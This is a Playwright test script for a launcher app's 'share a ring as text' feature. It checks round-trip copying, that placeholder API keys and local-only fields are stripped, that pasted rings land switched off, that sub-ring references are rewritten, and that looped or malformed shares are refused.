// A whole ring shared as text (pills.js ringShareText, copyRingText, readSharedRing, addSharedRing, ringRiskNotes,
// newRingDialog's Paste, pasteDialog; shell.js's Copy as text; rings.js wakeSubs): what travels, what stays here, that a pasted ring and its sub
// rings land off, wake with the ring's Active and can't open a ring already here, the caps and the review.
// tests/fixtures/shared-ring.json is real ringShareText output: it pins the format. With a folder it writes
// ring-share-*.png there: node tests/ring-share.test.js <dir>
const path = require("path");
const fs = require("fs");
const assert = require("assert");
const { chromium } = require(process.env.PLAYWRIGHT || "playwright");
const { launch } = require("./lib/browser");
const settingsPage = require("./lib/settings-page");
const { settled, pause, until } = require("./lib/wait");
const out = process.argv[2] || path.join(__dirname, "out");
let n = 0;
const ok = (c, m) => { if (!c) { console.error("FAIL: " + m); process.exit(1); } n++; };
const J = JSON.stringify;
const same = (a, b) => { try { assert.deepStrictEqual(a, b); return true; } catch (e) { return false; } };

const row = (name) => `#nav .nav-ring:has(.nl:text-is('${name}'))`;
const hi = (label, extra) => ({ label, steps: [{ type: "notify", text: "Hi" }], ...extra });
const withStep = (label, ...steps) => ({ label, steps });
const keysPill = (label) => withStep(label, { type: "keys", keys: "^v" });
const runPill = (label, command = "blender.exe") => withStep(label, { type: "run", command, args: "--background" });
const folder = (label, ring) => withStep(label, { type: "ring", ring });
const many = (k, make = hi) => Array.from({ length: k }, (_, i) => make("P" + i));
const share = (ring, rest) => J({ rondellRing: 1, ring: { name: "Shared", pills: [hi("One")], ...ring }, ...rest });
const ordered = (g) => g.pills.filter((x) => x.slot).sort((a, b) => settingsPage.CLOCKWISE.indexOf(a.slot) - settingsPage.CLOCKWISE.indexOf(b.slot));
const labels = (list) => list.map((x) => x.label);
// Each pill's steps, any depth
const walk = (list) => (list || []).flatMap((st) => [st, ...walk(st.yesSteps), ...walk(st.noSteps)]);
const ringSteps = (g) => g.pills.flatMap((x) => walk(x.steps)).filter((st) => st.type === "ring");

const MODELS = [{ id: "fast", name: "Fast", provider: "anthropic", model: "claude-a" }, { id: "smart", name: "Smart", provider: "anthropic", model: "claude-b" },
  { id: "gem", name: "Gem", provider: "google", model: "gemini-x" }];
const base = () => Object.assign(settingsPage.stock(), { models: JSON.parse(J(MODELS)) });
// Ring `r` in settings s, placed by `slots` (else clockwise from the top in pill order), its pills with ids
const addRing = (s, r, rules = []) => {
  r.pills.forEach((x, i) => { x.id = x.id || `${r.id}_p${i}`; if (x.slot === undefined) x.slot = settingsPage.CLOCKWISE[i]; });
  s.rings.push({ tap: "ring", ...r });
  s.rules.unshift(...rules.map((x, i) => ({ id: `rule_${r.id}_${i}`, ring: r.id, ...x })));
  return s;
};
const TOP_KEYS = ["rondellRing", "note", "ring", "subRings", "opens", "models"], RING_KEYS = ["name", "pills", "tap", "iconsOnly", "look", "sound", "hideCursor", "pick", "notApps"];
const STAYS_HERE = ["id", "hotkey", "gesture", "abbrev", "slot", "dontAskFiles", "pics"];
const LIMIT = 128 * 1024;

(async () => {
  fs.mkdirSync(out, { recursive: true });
  const browser = await launch(chromium, { fast: true });
  const errors = [];
  const { open, saved, allSaved } = settingsPage(browser, errors, out);
  const label = async (p, t) => p.evaluate((t) => { const d = document.createElement("div"); d.id = "shotLabel"; d.textContent = t; d.style.cssText = "position:fixed;left:12px;bottom:12px;z-index:99999;padding:4px 10px;border-radius:6px;background:#000c;color:#fff;font:600 13px sans-serif"; document.body.append(d); }, t);
  const shot = async (p, name, text) => { await label(p, text); await p.screenshot({ path: path.join(out, name) }); await p.evaluate(() => document.getElementById("shotLabel").remove()); };

  const read = (p, text) => p.evaluate((t) => readSharedRing(t), text);
  // As the dialog answers text: the ring's reader, else the pill's
  const answer = (p, text) => p.evaluate((t) => readSharedRing(t) || readSharedPill(t), text);
  // Read and add it as the dialog's Add does; the error, or the new ring and its sub rings as they landed
  const add = (p, text) => p.evaluate((t) => { const r = readSharedRing(t); if (!r || r.error) return r; addSharedRing(r); return { ring: ringById(r.ring.id), subRings: r.subRings.map((g) => ringById(g.id)), rules: rulesFor(r.ring.id) }; }, text);
  const textOf = (p, id) => p.evaluate((id) => ringShareText(ringById(id)), id);
  const ringNamed = (p, name) => p.evaluate((name) => S.settings.rings.find((g) => g.name === name) || null, name);
  const ringCount = (p) => p.evaluate(() => S.settings.rings.length);
  const toasts = (p) => p.$$eval(".toast", (l) => l.map((x) => x.textContent));
  const clearToasts = (p) => p.evaluate(() => document.querySelectorAll(".toast").forEach((t) => t.remove()));
  const stubClip = (p) => p.evaluate(() => { window.__clip = undefined; Object.defineProperty(navigator, "clipboard", { value: { writeText: async (t) => { window.__clip = t; } }, configurable: true }); });
  const clip = (p) => p.evaluate(() => window.__clip);
  const menuCopy = async (p, name) => { await p.click(row(name), { button: "right" }); await p.click(".popup [role=menuitem]:has-text('Copy as text')"); };
  const openPaste = async (p) => {
    if (!(await p.$(".sh-foot"))) await p.click(".pane-tabs .seg-b:has-text('Add pill')");
    await p.click(".sh-foot .btn:has-text('Paste')");
  };
  // A ring comes in by New ring's Paste tab (rings.js newRingDialog), a pill by Add pill's Paste
  const isRingText = (text) => { try { const v = JSON.parse(text); return !!v && typeof v === "object" && "rondellRing" in v; } catch (e) { return false; } };
  const openRingPaste = async (p) => {
    await p.click("#nav button.nav-new");
    await p.waitForSelector(".backdrop:not(.out) .modal");
    // (leaving a ring with unsaved edits, a pasted pill, asks first: Save keeps them)
    if (await p.$(".modal-foot .btn:has-text(\"Don't save\")")) { await p.click(".modal-foot .btn.primary:has-text('Save')"); await p.waitForSelector(".modal .dd"); }
    await p.click(".backdrop:not(.out) .modal .nr-tabs .seg-b:text-is('Paste')");
    await p.waitForSelector(".modal .paste-in");
  };
  const paste = async (p, text) => {
    if (isRingText(text)) { await openRingPaste(p); await p.fill(".paste-in", text); await p.click(".modal-foot .btn:has-text('Add ring')"); return; }
    await openPaste(p); await p.fill(".paste-in", text); await p.click(".modal-foot .btn:has-text('Add it')");
  };
  const openRing = async (p, name = "Text selected") => { await p.click(row(name)); await settled(p); };
  const modal = (p) => p.$(".backdrop:not(.out) .modal");
  // The review of a share, then Cancel: its title, its alert lines and its other lines, and what Cancel left
  const review = async (p, text) => {
    const was = await ringCount(p);
    await paste(p, text);
    await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')");
    const r = { title: await p.textContent(".backdrop:not(.out) .modal-head h2"), hi: await p.$$eval(".warn-list li.hi", (l) => l.map((x) => x.textContent)), low: await p.$$eval(".warn-list li:not(.hi)", (l) => l.map((x) => x.textContent)) };
    await p.click(".modal-foot .btn:has-text('Cancel')");
    await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')", { state: "detached" });
    r.left = (await ringCount(p)) === was;
    return r;
  };
  // Text the dialog must refuse: it stays open with this error and nothing lands, then Cancel
  const refuses = async (p, text, error, what) => {
    const was = await p.evaluate(() => JSON.stringify(S.settings.rings));
    await paste(p, text);
    const said = await p.textContent(".modal .pat-hint.bad");
    ok(said.includes(error) && !!(await modal(p)), what + ": the dialog stays open and says so: " + J(said));
    ok((await p.evaluate(() => JSON.stringify(S.settings.rings))) === was, what + ": nothing is added");
    await p.click(".modal-foot .btn:has-text('Cancel')");
    await p.waitForSelector(".paste-in", { state: "detached" });
  };

  // 1. Round trip, through the real menu and dialog: same pills in ring order, new ids, the tap and the ring's own settings
  let set = addRing(base(), { id: "ring_src", name: "Render", tap: "src_c", iconsOnly: true, notApps: ["obs64.exe"], hideCursor: true,
    look: { formation: "circle", motion: "orbit", gap: 21 }, sound: { sound: "klonk", volume: 33, open: true, choose: true }, pick: { sub: "release" },
    pills: [   // (array order isn't ring order)
      { ...hi("Third"), id: "src_c", slot: settingsPage.CLOCKWISE[2] },
      { ...withStep("First", { type: "if", test: "empty", yesSteps: [{ type: "notify", text: "Yes" }], noSteps: [{ type: "stop" }] }), id: "src_a", slot: settingsPage.CLOCKWISE[0], hint: "A hint", color: "#123456" },
      { ...hi("Second"), id: "src_b", slot: settingsPage.CLOCKWISE[1] },
    ] });
  let p = await open({ settings: set });
  await openRing(p);
  await stubClip(p);
  await p.click(row("Render"), { button: "right" });
  ok((await p.$$eval(".popup [role=menuitem]", (l) => l.map((x) => x.textContent.trim()))).includes("Copy as text"), "the nav ring's menu has Copy as text");
  await p.click(".popup [role=menuitem]:has-text('Copy as text')");
  const text1 = await clip(p);
  ok(text1 === (await textOf(p, "ring_src")), "the menu copies ringShareText's text");
  ok(same(await toasts(p), ["Copied"]), "no note to give: the toast just says Copied: " + J(await toasts(p)));
  const sent = JSON.parse(text1);
  ok(sent.rondellRing === 1 && same(labels(sent.ring.pills), ["First", "Second", "Third"]) && sent.ring.tap === 2, "the text has the pills in ring order, tap an index into them: " + J([labels(sent.ring.pills), sent.ring.tap]));
  await paste(p, text1);
  await p.waitForSelector(row("Render copy"));
  ok(!(await modal(p)), "no risk: no review");
  const from = await p.evaluate(() => ringById("ring_src"));
  let got = await ringNamed(p, "Render copy");
  ok(same(labels(ordered(got)), ["First", "Second", "Third"]), "the same pills in the same order: " + J(labels(ordered(got))));
  ok(same(ordered(got).map((x) => x.steps), ordered(from).map((x) => x.steps)), "with the same steps, lanes too");
  ok(ordered(got)[0].hint === "A hint" && ordered(got)[0].color === "#123456", "a pill's hint and colour travel");
  ok(got.id !== "ring_src" && got.pills.every((x) => !from.pills.some((q) => q.id === x.id)) && new Set(got.pills.map((x) => x.id)).size === 3, "the ring and its pills have new ids");
  ok(got.tap === "ring", "a pasted ring's quick tap opens the ring: the shared tap pill never runs on a tap (N120): " + got.tap);
  ok(got.pills.find((x) => x.label === "Third").slot, "the shared tap pill keeps its place in the ring");
  ok(got.iconsOnly === true && same(got.notApps, ["obs64.exe"]) && got.hideCursor === true, "iconsOnly, notApps and hideCursor survive: " + J([got.iconsOnly, got.notApps, got.hideCursor]));
  ok(same(got.sound, from.sound) && got.sound.sound === "klonk" && got.sound.volume === 33 && got.sound.open === true, "the sound survives: " + J(got.sound));
  ok(same(got.pick, from.pick) && got.pick.sub === "release", "the pick survives: " + J(got.pick));
  ok(same(got.look, from.look) && got.look.motion === "orbit" && got.look.gap === 21, "the look survives: " + J(got.look));
  ok(same(from.pills.map((x) => x.id), ["src_c", "src_a", "src_b"]), "the source ring is untouched");
  await p.close();

  // 2. What stays here: secrets and key-shaped text anywhere (a lane, a sub ring's pill), the pill fields of this PC, the spot
  const K1 = "sk-abcdefghijklmnopqrstuvwx1234", K2 = "ghp_abcdefghijklmnopqrstuvwxyz0123456789", K3 = "gsk_0123456789abcdefghijklmnop", K4 = "xai-abcdefghijklmnopqrstuvwx9876", K5 = "AIzaSyA1234567890abcdefghijklmnopqrstu";
  const SECRETS = ["hunter2hunter2", "s3cretHeaderValue", "p4ssw0rdvalue", K1, K2, K3, K4, K5];
  const api = (extra) => ({ type: "api", method: "POST", url: "https://api.example.com/v1?api_key=hunter2hunter2&q=1", headers: "x-api-key: s3cretHeaderValue\nAuthorization: Bearer {key.github}", body: '{"password":"p4ssw0rdvalue","q":"{selection}"}', ...extra });
  set = addRing(base(), { id: "ring_sub2", name: "Sub two", pills: [
    withStep("Sub api", { type: "api", method: "GET", url: "https://api.example.com/x", headers: "x-api-key: s3cretHeaderValue" }),
    withStep("Sub note", { type: "notify", text: "token " + K4 }),
  ] });
  addRing(set, { id: "ring_str", name: "Strip", look: { position: "fixed", spot: { x: 0.25, y: 0.5 } }, pills: [
    withStep("Api", api()),
    withStep("Plain key", { type: "notify", text: "use " + K1 + " here" }),
    withStep("Lane key", { type: "if", test: "empty", yesSteps: [{ type: "notify", text: K2 }], noSteps: [api({ url: "https://api.example.com/?token=" + K3 })] }),
    withStep("Pic", { type: "ai", model: "smart", message: "x", questions: [{ kind: "yesno", text: "Same as rondel-pic-1?" }], pics: { "rondel-pic-1": "data:image/png;base64,AAAA" } }),
    { ...withStep("Keyed", { type: "copy", text: K5 }), hotkey: "^!F7", abbrev: "zz", dontAskFiles: true },
    folder("Sub two", "ring_sub2"),
  ] });
  p = await open({ settings: set });
  await p.evaluate(() => { ringById("ring_str").pills.find((x) => x.label === "Keyed").gesture = { points: [[0, 0], [1, 1]] }; });
  const was = await p.evaluate(() => ringById("ring_str"));
  ok(was.look.position === "fixed" && was.look.spot && was.pills.find((x) => x.label === "Keyed").hotkey === "^!F7" && was.pills.find((x) => x.label === "Keyed").abbrev === "zz" && was.pills.find((x) => x.label === "Pic").steps[0].pics,
    "(the source really has a spot, a key, an abbreviation and pictures: " + J(was.look.position) + ")");
  let text = await textOf(p, "ring_str");
  for (const s of SECRETS) ok(!text.includes(s), "the text has no secret " + s);
  ok(text.includes("{key.github}"), "a {key.name} reference stays");
  let v = JSON.parse(text);
  ok(v.note.includes("Keys left out"), "the note says Keys left out: " + v.note);
  ok(v.note.includes("Pictures in questions aren’t copied"), "and that pictures stay: " + v.note);
  const allPills = [...v.ring.pills, ...v.subRings.flatMap((g) => g.pills)];
  ok(allPills.length === 8, "every pill is there, the sub ring's too: " + allPills.length);
  for (const k of STAYS_HERE) ok(allPills.every((x) => !(k in x)), "no pill has " + k);
  ok(!text.includes('"pics"') && !text.includes("base64"), "no pictures anywhere in the text");
  ok(!("position" in v.ring.look) && !("spot" in v.ring.look), "look.position and look.spot are out: " + J(Object.keys(v.ring.look)));
  ok(allPills.find((x) => x.label === "Plain key").steps[0].text === "use  here", "only the key leaves a step's text: " + J(allPills.find((x) => x.label === "Plain key").steps[0].text));
  ok(same(await p.evaluate(() => ringById("ring_str")), was) && (await p.evaluate(() => ringById("ring_sub2").pills[1].steps[0].text)) === "token " + K4, "copying strips the copy only: this PC's rings keep theirs");
  // on paste too: a look.position and spot in the text are ignored, the pill fields never land
  const handWritten = await read(p, share({ look: { position: "fixed", spot: { x: 0.9, y: 0.9 }, motion: "orbit" } }));
  ok(!("position" in handWritten.ring.look) && !("spot" in handWritten.ring.look) && handWritten.ring.look.motion === "orbit", "paste ignores look.position and look.spot, keeps the rest: " + J(handWritten.ring.look));
  await p.close();

  // 3. A pasted ring lands off with no way to open by itself, whatever the text says; saved; moving on asks nothing
  const gesture = { points: [[0, 0], [10, 0], [20, 0], [30, 0], [40, 0]] };
  const offText = share({ name: "Off test", id: "text", off: false, shared: false, lookId: "mine", hotkeys: ["^!j"], gesture,
    pills: [{ ...hi("Keyed"), id: "sel_improve", slot: "top", hotkey: "^!F7", gesture, abbrev: "zz", dontAskFiles: true }] });
  p = await open({ settings: base() });
  await openRing(p);
  await paste(p, offText);
  await p.waitForSelector(row("Off test"));
  got = await ringNamed(p, "Off test");
  ok(got.off === true, "a pasted ring is off, off: false in the text or not");
  for (const k of ["hotkeys", "gesture", "shared", "lookId"]) ok(!(k in got), "a pasted ring has no " + k);
  ok(got.id !== "text" && (await p.evaluate(() => ringById("text").name)) === "Text selected", "an id in the text is ignored: " + got.id);
  ok(got.pills[0].id !== "sel_improve", "as is a pill's id");
  for (const k of ["hotkey", "gesture", "abbrev", "dontAskFiles"]) ok(!(k in got.pills[0]), "a pasted pill has no " + k);
  let sv = await saved(p, (x) => x.rings.some((g) => g.name === "Off test" && g.off === true) && x.rules.some((r) => r.ring === got.id));
  ok(sv, "the ring and its rule are saved as they are made");
  ok((await p.textContent(row("Off test") + " .ring-off")) === "Off", "the nav row says Off");
  ok((await p.textContent(".when > .ring-off")) === "Off", "the page's Opens when row says Off");
  ok((await p.evaluate(() => curRing().name)) === "Off test", "the new ring is the one on the page");
  ok(same(await toasts(p), ["“Off test” is off until you turn on Active"]), "the toast says how to turn it on: " + J(await toasts(p)));
  await openRing(p);
  ok(!(await modal(p)) && (await p.evaluate(() => curRing().id)) === "text", "moving to another ring asks nothing and goes there");
  await p.close();

  // 4. Sub rings on copy: no ring id of this PC in the text; nested, two levels down, reached twice, in a lane, one that's gone
  set = base();
  addRing(set, { id: "ring_deep7x", name: "Deep", pills: [hi("Bottom")] });
  addRing(set, { id: "ring_mid7xx", name: "Mid", pills: [folder("Deep", "ring_deep7x")] });
  addRing(set, { id: "ring_both7x", name: "Both", pills: [hi("Shared one")] });
  addRing(set, { id: "ring_lane7x", name: "Lane", pills: [hi("In lane")] }, [{ when: "contains", values: ["x"] }]);
  addRing(set, { id: "ring_top7xx", name: "Top", pills: [
    folder("Mid", "ring_mid7xx"), folder("Both", "ring_both7x"), withStep("Both again", { type: "notify", text: "x" }, { type: "ring", ring: "ring_both7x" }),
    withStep("Lane way", { type: "if", test: "empty", yesSteps: [{ type: "ring", ring: "ring_lane7x" }] }),
    folder("Gone", "ring_gone7x"),
  ] }, [{ when: "contains", values: ["top"] }]);
  p = await open({ settings: set });
  await openRing(p);
  text = await textOf(p, "ring_top7xx");
  for (const id of ["ring_deep7x", "ring_mid7xx", "ring_both7x", "ring_lane7x", "ring_top7xx", "ring_gone7x"]) ok(!text.includes(id), "no real ring id in the text: " + id);
  v = JSON.parse(text);
  ok(same(v.subRings.map((g) => g.name).sort(), ["Both", "Deep", "Lane", "Mid"]), "each sub ring is listed once, a target with rules too: " + J(v.subRings.map((g) => g.name)));
  ok(new Set(v.subRings.map((g) => g.ref)).size === 4 && v.subRings.every((g) => /^s\d+$/.test(g.ref)), "with a ref each: " + J(v.subRings.map((g) => g.ref)));
  const refOf = (name) => v.subRings.find((g) => g.name === name).ref;
  const pillIn = (name) => v.ring.pills.find((x) => x.label === name);
  ok(pillIn("Mid").steps[0].ring === refOf("Mid"), "a folder pill's step is rewritten to a ref: " + J(pillIn("Mid").steps[0]));
  ok(same([pillIn("Both").steps[0].ring, pillIn("Both again").steps[1].ring], [refOf("Both"), refOf("Both")]), "two pills name the one ref");
  ok(pillIn("Lane way").steps[0].yesSteps[0].ring === refOf("Lane"), "a ring step inside a lane is rewritten too");
  ok(v.subRings.find((g) => g.name === "Mid").pills[0].steps[0].ring === refOf("Deep"), "a sub ring's own folder pill too");
  ok(pillIn("Gone").steps[0].ring === "", "a target that's gone is blank in the text");
  // (a new id may hold any letters, these rings' "7x" too: every uid here does)
  await p.evaluate(() => { let i = 0; window.realRandom = Math.random; Math.random = () => (285 * 36 ** 4 + i++ + 0.5) / 36 ** 6; });
  await paste(p, text);
  await p.click(".modal-foot .btn:has-text('Add anyway')");   // (reviewed: it says where the ring opens)
  await p.waitForSelector(row("Top copy"));
  await p.evaluate(() => { Math.random = window.realRandom; });
  got = await p.evaluate(() => ({ tree: ringTree().map(({ g, depth }) => [g.name, depth]), rings: S.settings.rings, rules: S.settings.rules }));
  const nw = (name) => got.rings.find((g) => g.name === name);
  ok(same(got.tree.slice(got.tree.findIndex(([x]) => x === "Top copy"), got.tree.findIndex(([x]) => x === "Top copy") + 4), [["Top copy", 0], ["Mid copy", 1], ["Deep copy", 2], ["Both copy", 1]]), "ringTree nests the sub rings under the new ring, two levels down at depth 2: " + J(got.tree));
  ok(got.tree.some(([x, d]) => x === "Lane copy" && d === 1), "a lane's sub ring at depth 1 too: " + J(got.tree));
  const newIds = ["Mid copy", "Deep copy", "Both copy", "Lane copy"].map((x) => nw(x).id);
  ok(new Set(newIds).size === 4 && !newIds.some((x) => ["ring_deep7x", "ring_mid7xx", "ring_both7x", "ring_lane7x"].includes(x)), "the sub rings have new ids: " + newIds);
  ok(got.rings.filter((g) => g.name === "Both copy").length === 1, "a sub ring reached from two pills lands once");
  const topNew = nw("Top copy");
  const stepOf = (name) => topNew.pills.find((x) => x.label === name).steps;
  ok(stepOf("Mid copy")[0].ring === nw("Mid copy").id, "a folder pill's ref is back to the new id, its label following: " + J(labels(topNew.pills)));
  ok(stepOf("Both copy")[0].ring === nw("Both copy").id && stepOf("Both again")[1].ring === nw("Both copy").id, "both pills open the one new ring");
  ok(stepOf("Lane way")[0].yesSteps[0].ring === nw("Lane copy").id, "the lane's step too");
  ok(nw("Mid copy").pills[0].steps[0].ring === nw("Deep copy").id, "and the sub ring's own");
  ok(same(stepOf("Gone"), []), "the step to a ring that's gone is dropped, the pill stays: " + J(stepOf("Gone")));
  for (const name of ["Mid copy", "Deep copy", "Both copy", "Lane copy"]) ok(!got.rules.some((r) => r.ring === nw(name).id) && nw(name).off === true, name + " has no rules and is off");
  ok(got.rules.filter((r) => r.ring === topNew.id).length === 1 && topNew.off === true, "the top ring has its one rule and is off");
  ok((await p.textContent(`#nav .nav-ring.sub:has(.nl:text-is('Mid copy')) .nl`)) === "Mid copy", "the nav shows the sub ring as a sub row");
  ok((await p.textContent(`#nav .nav-ring.sub:has(.nl:text-is('Mid copy')) .ring-off`)) === "Off", "with Off on it");
  await p.close();

  // 5. A step can only name a ring in the text, so a pasted ring can never open one already here
  p = await open({ settings: base() });
  await openRing(p);
  let r = await read(p, share({ pills: [
    folder("Bad ref", "s9"), folder("Mine", "text"), withStep("Keeps", { type: "notify", text: "x" }, { type: "ring", ring: "files" }),
    withStep("In a lane", { type: "if", test: "empty", yesSteps: [{ type: "ring", ring: "files" }, { type: "notify", text: "y" }] }),
    folder("Good", "s1"),
  ] }, { subRings: [{ ref: "s1", name: "Reachable", pills: [folder("Back home", "nothing")] }, { ref: "s2", name: "Unreachable", pills: [hi("No way in")] }] }));
  ok(!r.error && same(labels(r.ring.pills), ["Bad ref", "Mine", "Keeps", "In a lane", "Good"]), "a pill whose ring step is dropped stays: " + J(r.error || labels(r.ring.pills)));
  ok(same(r.ring.pills[0].steps, []) && same(r.ring.pills[1].steps, []), "a step naming no ref in the text, and one naming a ring of this PC, are dropped: " + J(r.ring.pills[1].steps));
  ok(same(r.ring.pills[2].steps.map((x) => x.type), ["notify"]), "only the ring step goes from a pill of several");
  ok(same(r.ring.pills[3].steps[0].yesSteps.map((x) => x.type), ["notify"]), "and from a lane");
  ok(same(r.subRings.map((g) => g.name), ["Reachable"]), "an unreachable sub ring isn't made: " + J(r.subRings.map((g) => g.name)));
  ok(r.ring.pills[4].steps[0].ring === r.subRings[0].id, "a good ref leads to the sub ring");
  ok(same(r.subRings[0].pills[0].steps, []), "a sub ring's own step to a ring here is dropped too");
  const here = await p.evaluate(() => S.settings.rings.map((g) => g.id));
  ok([r.ring, ...r.subRings].flatMap(ringSteps).every((st) => !here.includes(st.ring)), "no step of the result names a ring already here");
  // a ref or id in the text that is a ring id here doesn't take that ring over
  r = await read(p, share({ pills: [folder("Sneaky", "text")] }, { subRings: [{ ref: "text", id: "files", name: "Fake", pills: [hi("x")] }] }));
  ok(r.subRings.length === 1 && !here.includes(r.subRings[0].id) && r.ring.pills[0].steps[0].ring === r.subRings[0].id, "a ref shaped like a ring here gets a new id: " + J(r.subRings[0] && r.subRings[0].id));
  r = await read(p, share({ pills: [folder("A", "s1")] }, { subRings: [{ ref: "s1", name: "One", pills: [hi("x")] }, { ref: "s1", name: "Two", pills: [hi("y")] }] }));
  ok(r.error === "That text has no ring in it.", "duplicate refs are refused: " + J(r.error));
  r = await read(p, share({ pills: [hi("A")] }, { subRings: [{ name: "No ref", pills: [hi("x")] }] }));
  ok(r.error === "That text has no ring in it.", "a sub ring with no ref is refused: " + J(r.error));
  r = await read(p, share({ pills: [hi("A")] }, { subRings: [{ ref: 7, name: "Number ref", pills: [hi("x")] }] }));
  ok(r.error === "That text has no ring in it.", "as is a ref that isn't text: " + J(r.error));
  await p.close();

  // 6. Loops: refused on paste, and on copy with a toast
  const LOOP = "That ring’s sub rings open each other.";
  p = await open({ settings: base() });
  await openRing(p);
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "A", pills: [folder("To B", "s2")] }, { ref: "s2", name: "B", pills: [folder("To A", "s1")] }] }));
  ok(r.error === LOOP, "s1 to s2 to s1 is refused: " + J(r.error));
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "A", pills: [folder("To A", "s1")] }] }));
  ok(r.error === LOOP, "s1 to s1 is refused: " + J(r.error));
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "A", pills: [withStep("Lane", { type: "if", test: "empty", noSteps: [{ type: "ring", ring: "s1" }] })] }] }));
  ok(r.error === LOOP, "a loop through a lane is refused: " + J(r.error));
  r = await read(p, share({ pills: [hi("No way in")] }, { subRings: [{ ref: "s1", name: "A", pills: [folder("To B", "s2")] }, { ref: "s2", name: "B", pills: [folder("To A", "s1")] }] }));
  ok(!r.error && r.subRings.length === 0, "a loop the ring can't reach isn't judged and isn't made: " + J(r.error));
  r = await read(p, share({ pills: [folder("L", "s1"), folder("R", "s2")] }, { subRings: [{ ref: "s1", name: "A", pills: [folder("D", "s3")] }, { ref: "s2", name: "B", pills: [folder("D", "s3")] }, { ref: "s3", name: "C", pills: [hi("x")] }] }));
  ok(!r.error && r.subRings.length === 3, "two ways to one ring aren't a loop: " + J(r.error));
  const ringsThen = await ringCount(p);
  await paste(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "A", pills: [folder("To A", "s1")] }] }));
  ok((await p.textContent(".modal .pat-hint.bad")).includes(LOOP) && (await ringCount(p)) === ringsThen, "the dialog shows it and adds nothing");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  // loops made by hand on this PC
  await p.evaluate(() => { const a = ringById("files"), b = ringById("programs"); a.pills.push(normPill({ label: "To b", slot: "", steps: [{ type: "ring", ring: "programs" }] })); b.pills.push(normPill({ label: "To a", steps: [{ type: "ring", ring: "files" }] })); insertPill(a, a.pills.at(-1)); insertPill(b, b.pills.at(-1)); });
  ok((await p.evaluate(() => ringShareText(ringById("files")))) === null, "ringShareText returns null on a loop");
  await stubClip(p);
  await clearToasts(p);
  await menuCopy(p, "File selected");
  ok(same(await toasts(p), ["This ring’s sub rings open each other, so it can’t be copied as text"]) && (await clip(p)) === undefined, "the menu shows the toast and copies nothing: " + J(await toasts(p)));
  await p.evaluate(() => { const a = ringById("text"); a.pills.push(normPill({ label: "Self", steps: [{ type: "ring", ring: "text" }] })); insertPill(a, a.pills.at(-1)); });
  ok((await p.evaluate(() => ringShareText(ringById("text")))) === null, "a ring opening itself is a loop too");
  await p.close();

  // 7. opensIn (text from before opens): a name, no path; one rule before the first catch-all
  p = await open({ settings: base() });
  await openRing(p);
  for (const bad of ["C:\\x\\y.exe", "a/b.exe", "notepad", "x.exe:y", "", 5, null]) {
    r = await read(p, share({}, { opensIn: ["fine.exe", bad] }));
    ok(r.error && r.error.endsWith("isn’t a program name."), "opensIn " + J(bad) + " refuses: " + J(r));
  }
  r = await read(p, share({}, { opensIn: 5 }));
  ok(r.error === "“5” isn’t a program name.", "opensIn a number refuses: " + J(r));
  r = await read(p, share({}, { opensIn: ["блендер.exe", "画图.exe", "NotePad.EXE", " paint.exe ", "notepad.exe"] }));
  ok(r.opens.length === 1 && r.opens[0].when === "any" && same(r.opens[0].apps, ["блендер.exe", "画图.exe", "notepad.exe", "paint.exe"]), "Cyrillic and CJK names pass; names are as a rule keeps them, once each: " + J(r));
  const rulesThen = await p.evaluate(() => ({ at: catchAllAt(), catchAll: S.settings.rules[catchAllAt()].id, n: S.settings.rules.length }));
  ok(rulesThen.at === 1, "(the stock rules: Files, then the catch-alls: " + rulesThen.at + ")");
  got = await add(p, share({ name: "Apps" }, { opensIn: ["блендер.exe", "画图.exe"] }));
  ok(got.rules.length === 1 && got.rules[0].when === "any" && same(got.rules[0].apps, ["блендер.exe", "画图.exe"]), "opensIn: exactly one any rule with those apps: " + J(got.rules));
  let rules = await p.evaluate(() => S.settings.rules.map((x) => [x.ring, x.id]));
  ok(rules[rulesThen.at][0] === got.ring.id && rules[rulesThen.at + 1][1] === rulesThen.catchAll && rules.length === rulesThen.n + 1, "placed before the first catch-all: " + J(rules));
  for (const [what, extra] of [["absent", {}], ["[]", { opensIn: [] }], ["null", { opensIn: null }]]) {
    const at = await p.evaluate(() => catchAllAt());
    got = await add(p, share({ name: "No apps " + what }, extra));
    rules = await p.evaluate(() => S.settings.rules.map((x) => x.ring));
    ok(got.rules.length === 1 && got.rules[0].when === "contains" && !(got.rules[0].apps || []).length && rules[at] === got.ring.id, "opensIn " + what + ": one contains rule before the catch-alls: " + J(got.rules));
  }
  // a file rule (the gallery's Images: png, jpg, jpeg, webp) lands before the stock plain Files rule, which would catch it
  // (else "File selected" would always win); the rings above, with none, stay after it
  const filesAt = await p.evaluate(() => S.settings.rules.findIndex((x) => x.id === "rule_files"));
  got = await add(p, share({ name: "Images" }, { opens: [{ when: "files", types: ["png", "jpg", "jpeg", "webp"] }] }));
  rules = await p.evaluate(() => S.settings.rules.map((x) => [x.ring, x.id]));
  const imagesNote = await p.evaluate((id) => whenNote(ringById(id), rulesFor(id)) || "", got.ring.id);
  ok(got.rules.length === 1 && same(got.rules[0].types, ["png", "jpg", "jpeg", "webp"]) && filesAt === 0 && rules[filesAt][0] === got.ring.id && rules[filesAt + 1][1] === "rule_files"
    && !/comes first/.test(imagesNote), "a pasted file rule lands before the stock Files rule; Opens when has no 'comes first' note: " + J(rules) + " " + imagesNote);
  // a corner ring wins over a place ring (the gallery's Window, Quick settings, then Screen): a rule with a corner lands
  // before the first one with Under and none, still before the catch-alls; one with Under alone goes where any ring does
  const WIN = { opens: [{ when: "any", under: { what: "titlebar" } }] }, QS = { opens: [{ when: "any", under: { what: "taskbar" } }] };
  const SCREEN = { opens: [{ when: "nothing", at: { area: "corner", corner: "top-left" } }] };
  const ruleIds = () => p.evaluate(() => S.settings.rules.map((x) => x.id));
  const textAt = () => p.evaluate(() => S.settings.rules.findIndex((x) => x.id === "rule_text"));
  const ringAtTab = (id) => p.evaluate((id) => S.settings.rings.findIndex((g) => g.id === id), id);
  const winAt = await p.evaluate(() => catchAllAt());
  const win = await add(p, share({ name: "Window" }, WIN));
  ok((await ruleIds())[winAt] === win.rules[0].id, "Window (Under, no corner) lands before the first catch-all, as any ring: " + J(await ruleIds()));
  const qs = await add(p, share({ name: "Quick settings" }, QS));
